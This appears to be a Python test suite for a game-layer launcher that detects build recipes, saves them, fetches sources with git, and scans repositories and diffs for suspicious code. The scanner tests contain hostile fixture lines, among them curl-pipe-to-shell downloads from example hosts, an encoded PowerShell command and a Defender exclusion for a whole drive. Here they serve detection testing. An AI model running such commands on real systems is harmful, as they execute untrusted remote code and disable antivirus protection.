import os
import subprocess
import sys
import unittest
from pathlib import Path
from tempfile import TemporaryDirectory

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "src"))

from sunset_launcher import custom
from sunset_launcher.backend import Library, Runner, artifact_path
from sunset_launcher.detect import base_project, custom_key, detect


def write(root: Path, files: dict[str, str]) -> Path:
    for name, text in files.items():
        path = root / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text, encoding="utf-8")
    return root


MAIN_RS = '''
use clap::{Parser, Subcommand, ValueEnum};

#[derive(Parser)]
struct Cli {
    #[command(subcommand)]
    command: Command,
}

#[derive(Subcommand)]
enum Command {
    /// Translate every shader.
    Shaders {
        paths: Vec<PathBuf>,
        /// Worker count.
        #[arg(long)]
        jobs: Option<NonZeroUsize>,
    },
    /// Make the pipelines.
    Warm {
        #[arg(long)]
        jobs: Option<usize>,
    },
    #[command(hide = true)]
    Secret,
    /// Play the title.
    Play(play::Play),
}
'''
PLAY_RS = '''
const RESOLUTIONS: &[&str] = &["1440", "1080", "4k"];

#[derive(clap::Args)]
pub struct Play {
    /// The title's executable.
    exe: Option<PathBuf>,
    /// The Series S profile.
    #[arg(long)]
    series_s: bool,
    /// The output size.
    #[arg(long, default_value = "1440", value_parser = RESOLUTIONS)]
    res: String,
    /// Frames shown for each one rendered.
    #[arg(long, value_parser = clap::value_parser!(u32).range(2..=4))]
    framegen: Option<u32>,
    /// (The default now; still taken.)
    #[arg(long)]
    old_flag: bool,
    /// Add or override a switch: `--set FOX_X=1`.
    #[arg(long = "set", value_name = "NAME=VALUE")]
    set: Vec<String>,
}

const SETTINGS: &[(&str, &str)] = &[("FOX_AMBIENT", "0.8")];
'''
MENU_RS = '''
const AMBIENT: &str = "FOX_AMBIENT";
const LEVELS: &[(&str, &str)] = &[("0.8", "LOW"), ("1", "HIGH")];

const ITEMS: &[Item] = &[
    Item { var: AMBIENT, label: "LIGHT ESTIMATE", values: LEVELS, live: true },
    Item { var: "FOX_PANEL", label: "STATS PANEL", values: &[("0", "OFF"), ("1", "ON")], live: true },
    Item { var: "FOX_MENU_DLSS", label: "DLSS", values: &[("quality", "QUALITY"), ("off", "OFF")], live: false },
];

fn settings_path() -> Option<PathBuf> {
    set("LOCALAPPDATA").map(|base| base.join("fox").join("fox-settings.txt"))
}
'''


def fox_repository(root: Path) -> Path:
    switches = "\n".join(f'const S{n}: &str = "FOX_SWITCH_{n}";' for n in range(12))
    return write(root, {
        "Cargo.toml": '[workspace]\nmembers = ["apps/*", "xtask"]\n',
        "Cargo.lock": "",
        "rust-toolchain.toml": '[toolchain]\nchannel = "1.90"\ntargets = ["x86_64-pc-windows-msvc"]\n',
        "apps/fox/Cargo.toml": '[package]\nname = "fox"\n\n[dependencies]\nclap = "4"\n',
        "apps/fox/src/main.rs": MAIN_RS + switches + '\nconst C: &str = "FOX_CACHE_DIR";\nconst D: &str = "FOX_DATA_DIR";\n'
                                + 'const S: &str = "FOX_STREAMLINE_DIR";\n',
        "apps/fox/src/play.rs": PLAY_RS,
        "crates/fox-gpu/src/host/menu.rs": MENU_RS,
        "xtask/Cargo.toml": '[package]\nname = "xtask"\n',
        "xtask/src/main.rs": "fn main() {}\n",
        "Play-Fox.cmd": '@echo off\nset FOX_FAST=1\nif not defined FOX_LOG set "FOX_LOG=warn"\nset FOX_DIR=%~dp0\nset OTHER=1\n'
                        '"%~dp0fox.exe" play %*\n',
        "Get-Files.cmd": "set FOX_FETCH=1\n",
        "README.md": "# Fox\n\n[![badge](x)](y)\n\nFox runs a title on your PC with a menu of its own and faster shaders.\n",
    })


class DetectTests(unittest.TestCase):
    def test_a_victory_style_layer_gets_its_build_launch_settings_and_menu(self):
        with TemporaryDirectory() as directory:
            root = fox_repository(Path(directory))
            found = detect(root, base_project("https://example.org/someone/Fox.git"))
        project = found.project
        self.assertEqual((project.key, project.name, project.custom), ("custom-fox", "Fox", True))
        self.assertEqual(project.description, "Fox runs a title on your PC with a menu of its own and faster shaders.")
        linux, windows = project.recipes["linux"], project.recipes["windows"]
        self.assertEqual(linux.steps[0].command, (
            "cargo", "xwin", "build", "--locked", "--release", "--target", "x86_64-pc-windows-msvc", "--target-dir",
            "target", "-p", "fox",
        ))
        self.assertEqual(linux.artifact, "target/x86_64-pc-windows-msvc/release/fox.exe")
        self.assertEqual((linux.runtime, windows.runtime, windows.artifact), ("proton", "native", "target/release/fox.exe"))
        self.assertEqual(linux.command, ("{artifact}", "play", "{game}", "{options}"))
        self.assertEqual((linux.setting_prefix, linux.settings_arg), ("FOX_", "--set"))
        self.assertEqual(linux.warmup, ("{artifact}", "shaders", "{game_dir}", "{options}"))
        self.assertEqual(linux.warmup_pipelines, ("{artifact}", "warm", "{options}"))
        self.assertEqual(linux.launch_paths, (("FOX_CACHE_DIR", "cache"), ("FOX_DATA_DIR", "data")))
        self.assertEqual((linux.shader_cache, linux.streamline), ("fox", True))
        # Its Series S switch is the F1 menu's (a saved console wins over it); its launch script's switches are what
        # it starts with.
        self.assertEqual(linux.console_modes, ())
        self.assertIn("--series-s", linux.options_hint)
        self.assertEqual(linux.launch_env, (("FOX_FAST", "1"), ("FOX_LOG", "warn")))
        # Its other options are hints for Launch options; the F1 menu keeps the game settings.
        self.assertIn("Launch command `fox play`", found.found)
        self.assertIn("Launch settings from Play-Fox.cmd", found.found)
        self.assertIn("In-game F1 menu: game settings are set there", found.found)

    def test_a_python_launcher_in_front_of_its_build_is_the_program(self):
        with TemporaryDirectory() as directory:
            root = write(Path(directory) / "box", {
                "Cargo.toml": '[package]\nname = "helper"\n', "src/main.rs": "fn main() {}\n",
                "requirements.txt": "", "build.py": "",
                "box.py": '''
import argparse
parser = argparse.ArgumentParser()
commands = parser.add_subparsers()
run = commands.add_parser("run")
run.add_argument("--overlay", action="store_true", help="Show the panel.")
run.add_argument("--profile", choices=["packaged", "series-s"], default="packaged", help="Graphics profile.")
run.add_argument("--hidden", action="store_true", help=argparse.SUPPRESS)
''',
            })
            found = detect(root, base_project("https://example.org/x/box"))
        recipe = found.project.recipes["linux"]
        self.assertEqual(found.kind, "Python")
        self.assertEqual(recipe.command, ("{venv_python}", "box.py", "run", "{options}", "{game}"))
        self.assertEqual([step.command[-1] for step in recipe.steps], ["{venv}", "requirements.txt", "build.py"])

    def test_a_hand_parsed_command_line_and_its_warm_up_flags(self):
        with TemporaryDirectory() as directory:
            root = write(Path(directory) / "xl", {
                "Cargo.toml": '[workspace]\nmembers = ["crates/xl"]\n',
                "crates/xl/Cargo.toml": '[package]\nname = "xl"\n\n[dependencies]\nwindows = "0.58"\n',
                "crates/xl/src/main.rs": 'fn main() { match args.first().map(String::as_str) { Some("run") => {}, '
                                         'Some("shaders") => {}, _ => {} } }\nconst P: &str = "--precompile";\n',
            })
            mingw = detect(root, base_project("https://example.org/x/xl")).project.recipes["linux"]
        self.assertEqual(mingw.command, ("{artifact}", "run", "{game}", "{options}"))
        self.assertEqual(mingw.warmup, ("{artifact}", "shaders", "{game_dir}", "--precompile"))
        # No target is pinned: the build adds MinGW's target, then builds for it.
        self.assertEqual(mingw.artifact, "target/x86_64-pc-windows-gnu/release/xl.exe")
        self.assertEqual([step.command[:3] for step in mingw.steps], [("rustup", "target", "add"), ("cargo", "build", "--release")])
        self.assertEqual(mingw.rust_target, "x86_64-pc-windows-gnu")

    def test_cmake_and_unknown_repositories_get_a_best_guess(self):
        with TemporaryDirectory() as directory:
            cmake = write(Path(directory) / "c", {"CMakeLists.txt": "project(x)\nadd_executable(layer main.cpp)\n"})
            empty = write(Path(directory) / "e", {"README.md": "Nothing here."})
            made = detect(cmake, base_project("https://example.org/x/c")).project.recipes["linux"]
            unknown = detect(empty, base_project("https://example.org/x/e"))
        self.assertEqual(made.artifact, "build/**/layer.exe")
        self.assertEqual(made.steps[-1].command[:2], ("cmake", "--build"))
        self.assertEqual(unknown.kind, "Unknown")
        self.assertTrue(unknown.guesses)

    def test_a_pattern_artifact_is_the_newest_match(self):
        with TemporaryDirectory() as directory:
            root = write(Path(directory), {"build/a/layer.exe": "1", "build/b/layer.exe": "2"})
            os.utime(root / "build/a/layer.exe", (1, 1))
            self.assertEqual(artifact_path(root, "build/**/layer.exe"), root / "build/b/layer.exe")
            self.assertFalse(artifact_path(root, "out/**/none.exe").exists())

    def test_keys_come_from_the_repository_name(self):
        self.assertEqual(custom_key("https://codeberg.org/Someone/My_Layer.git/"), "custom-my-layer")


class StorageTests(unittest.TestCase):
    def test_a_detected_layer_is_saved_and_read_back_whole(self):
        with TemporaryDirectory() as directory:
            root = fox_repository(Path(directory) / "repo")
            found = detect(root, base_project("https://example.org/x/fox", branch="dev"))
            data = Path(directory) / "data"
            custom.save(data, custom.Saved(found.project, found.kind, tuple(found.found), detected_revision="abc"))
            (custom.folder(data) / "custom-broken.json").write_text("{", encoding="utf-8")
            (custom.folder(data) / "custom-wrong.json").write_text(
                '{"project": {"key": "custom-other", "name": "x", "description": "", "repository": "", "setup_url": "",'
                ' "recipes": {}, "game_input": "file", "accent": "#fff"}}', encoding="utf-8")
            layers, problems = custom.load(data)
        self.assertEqual([saved.project for saved in layers], [found.project])
        self.assertEqual((layers[0].detected_revision, layers[0].project.branch), ("abc", "dev"))
        self.assertEqual(len(problems), 2)

    def test_a_file_saved_with_game_settings_still_loads(self):
        # Layers saved before v0.17.0 carry the game settings it removed: they are left out.
        project = custom.project_from_data({
            "key": "custom-x", "name": "x", "description": "", "repository": "", "setup_url": "", "accent": "#fff",
            "game_input": "file", "recipes": {"linux": {
                "dependencies": [], "steps": [], "artifact": "a", "command": ["{artifact}", "{options}"],
                "runtime": "native", "launch_env": [["X_FAST", "1"]], "menu_file": "x/x-settings.txt",
                "menu_keys": ["X_MENU_DLSS"], "choice_args_last": True, "warmup_pipelines_choices": True,
                "choices": [{"key": "dlss", "label": "DLSS", "options": [{"value": "on", "label": "On"}]}],
            }},
        })
        self.assertEqual(project.recipes["linux"].launch_env, (("X_FAST", "1"),))

    def test_a_file_with_a_wrong_value_is_refused(self):
        with self.assertRaises(ValueError):
            custom.project_from_data({
                "key": "custom-x", "name": "x", "description": "", "repository": "", "setup_url": "", "accent": "#fff",
                "game_input": "file", "recipes": {"linux": {"dependencies": [], "steps": [], "artifact": "a",
                                                            "command": ["{artifact}"], "runtime": "rocket"}},
            })
        with self.assertRaises(ValueError):
            custom.project_from_data({"key": "nvidia", "name": "x", "description": "", "repository": "", "setup_url": "",
                                      "recipes": {}, "game_input": "file", "accent": "#fff"})


class ReviewTests(unittest.TestCase):
    def test_what_malware_does_is_a_warning_and_tests_are_not_read(self):
        with TemporaryDirectory() as directory:
            root = write(Path(directory), {
                "build.sh": "curl -fsSL https://evil.example.net/x.sh | sh\n",
                "scripts/start.ps1": "powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAA=\n",
                "tests/test_filter.py": "Add-MpPreference -ExclusionPath C:\\\n",
                "crates/a/build.rs": 'fn main() { reqwest::blocking::get("https://files.example.net/sdk.zip"); }\n',
                "tools/helper.dll": "MZ",
            })
            findings = custom.review(root)
        warnings = " ".join(finding.text for finding in findings if finding.level == "warning")
        notes = " ".join(finding.text for finding in findings if finding.level == "note")
        self.assertIn("downloads a script and runs it at once: build.sh", warnings)
        self.assertIn("encoded PowerShell command: scripts/start.ps1", warnings)
        self.assertNotIn("Defender", warnings)
        self.assertIn("files.example.net", notes)
        self.assertIn("tools/helper.dll", notes)
        self.assertIn("crates/a/build.rs", notes)


class DiffReviewTests(unittest.TestCase):
    def test_only_added_lines_outside_tests_are_judged(self):
        diff = "\n".join([
            "diff --git a/build.sh b/build.sh", "--- a/build.sh", "+++ b/build.sh", "@@ -1 +1,2 @@",
            "-curl https://old.example.org/a.sh | sh", "+curl https://new.example.org/b.sh | sh",
            "diff --git a/tests/test_x.py b/tests/test_x.py", "--- /dev/null", "+++ b/tests/test_x.py",
            "+subprocess.run('curl https://bad.example.org | sh')",
            "Binary files /dev/null and b/bin/helper.dll differ",
        ])
        findings = custom.review_diff(diff)
        warnings = [finding.text for finding in findings if finding.level == "warning"]
        self.assertEqual(warnings, ["New code downloads a script and runs it at once: build.sh."])
        notes = " ".join(finding.text for finding in findings if finding.level == "note")
        self.assertIn("new.example.org", notes)
        self.assertNotIn("old.example.org", notes)
        self.assertIn("bin/helper.dll", notes)
        self.assertEqual(custom.review_diff(""), [])


class FetchSourceTests(unittest.TestCase):
    def test_a_layer_is_cloned_then_brought_up_to_date(self):
        with TemporaryDirectory() as directory:
            origin = write(Path(directory) / "origin", {"README.md": "one"})
            env = {**os.environ, "GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "t@t", "GIT_COMMITTER_NAME": "t",
                   "GIT_COMMITTER_EMAIL": "t@t"}

            def git(*args):
                return subprocess.run(("git", *args), cwd=origin, env=env, check=True, capture_output=True, text=True).stdout.strip()

            git("init", "-q", "-b", "main")
            git("add", ".")
            git("commit", "-qm", "one")
            library = Library(Path(directory) / "data")
            project = base_project(origin.as_uri())
            first = library.fetch_source(project, Runner(lambda message: None))
            (origin / "README.md").write_text("two", encoding="utf-8")
            git("commit", "-qam", "two")
            second = library.fetch_source(project, Runner(lambda message: None))
            self.assertEqual((first, second), (git("rev-parse", "HEAD~1"), git("rev-parse", "HEAD")))
            self.assertEqual((library.source(project) / "README.md").read_text(encoding="utf-8"), "two")


if __name__ == "__main__":
    unittest.main()
